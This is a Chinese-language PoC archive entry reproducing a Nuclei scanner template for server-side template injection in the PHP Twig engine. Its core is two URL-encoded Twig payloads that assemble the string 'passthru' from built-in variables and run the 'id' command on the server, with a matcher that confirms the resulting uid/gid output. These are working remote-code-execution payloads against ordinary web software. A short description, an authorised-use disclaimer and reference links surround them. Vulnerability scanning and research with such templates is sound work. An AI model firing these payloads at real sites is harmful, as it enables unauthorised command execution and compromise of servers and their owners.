---
title: 'twig-ssti: Twig - Server Side Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Twig
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/twig-ssti.yaml
biupoc_url: https://poc.biu.life/ti/rm8RQVU0bmnfPG9Zds6G8f1dj1tMGXt0jFnuX04snvm2uRmEFFWqpj3Yvxy11UqnnU5-Jfm-cOUQI9GP-WnJ3i0FJ4maXQ
references:
- https://portswigger.net/web-security/server-side-template-injection
- https://owasp.org/www-project-web-security-testing-guide/v41/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server_Side_Template_Injection
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/
- https://heapcreate.com/posts/understanding_ssti/
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://blackhat.com/docs/us-15/materials/us-15-Kettle-Server-Side-Template-Injection-RCE-For-The-Modern-Web-App-wp.pdf
- https://pentesterlab.com/exercises/ssti-02
- https://www.kayssel.com/newsletter/issue-32/
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://research.checkpoint.com/2024/server-side-template-injection-transforming-web-applications-from-assets-to-liabilities/
- https://twig.symfony.com/
- https://github.com/getgrav/grav/security/advisories/GHSA-2m7x-c7px-hp58
---

# twig-ssti: Twig - Server Side Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rm8RQVU0bmnfPG9Zds6G8f1dj1tMGXt0jFnuX04snvm2uRmEFFWqpj3Yvxy11UqnnU5-Jfm-cOUQI9GP-WnJ3i0FJ4maXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Twig
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Twig, a PHP template engine, posed significant challenges in crafting a working payload due to its built-in and default configurations, particularly in string creation. However, by utilizing the block feature and the built-in _charset variable, Attacker successfully developed a payload by nesting these elements together.

## PoC

```yaml
id: twig-ssti

info:
  name: Twig - Server Side Template Injection
  author: ritikchaddha
  severity: high
  description: |
    Twig, a PHP template engine, posed significant challenges in crafting a working payload due to its built-in and default configurations, particularly in string creation. However, by utilizing the block feature and the built-in _charset variable, Attacker successfully developed a payload by nesting these elements together.
  reference:
    - https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
  metadata:
    max-request: 1
  tags: twig,ssti,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{%block%20U%}id000passthru{%endblock%}{%set%20x=block(_charset%7Cfirst)%7Csplit(000)%}{{[x%7Cfirst]%7Cmap(x%7Clast)%7Cjoin}}"
        - "{{id~passthru~_context%7Cjoin%7Cslice(2,2)%7Csplit(000)%7Cmap(_context%7Cjoin%7Cslice(5,8))}}"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=[0-9]+.*gid=[0-9]+.*"
# digest: 4a0a0047304502203df49907603c316f0f529b945a7172647945eae6b34778b12d061bc04881f02a022100918e3630ae50e5face04ff0943a357b3af2fcbc228c2dc1c3c9ac5e2579281cc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_twig-ssti-twig-server-side-template-injection.yaml`](../../pocs/2025/2025_twig-ssti-twig-server-side-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/twig-ssti.yaml
- https://portswigger.net/web-security/server-side-template-injection
- https://owasp.org/www-project-web-security-testing-guide/v41/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server_Side_Template_Injection
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/
- https://heapcreate.com/posts/understanding_ssti/
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://blackhat.com/docs/us-15/materials/us-15-Kettle-Server-Side-Template-Injection-RCE-For-The-Modern-Web-App-wp.pdf
- https://pentesterlab.com/exercises/ssti-02
- https://www.kayssel.com/newsletter/issue-32/
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://research.checkpoint.com/2024/server-side-template-injection-transforming-web-applications-from-assets-to-liabilities/
- https://twig.symfony.com/
- https://github.com/getgrav/grav/security/advisories/GHSA-2m7x-c7px-hp58
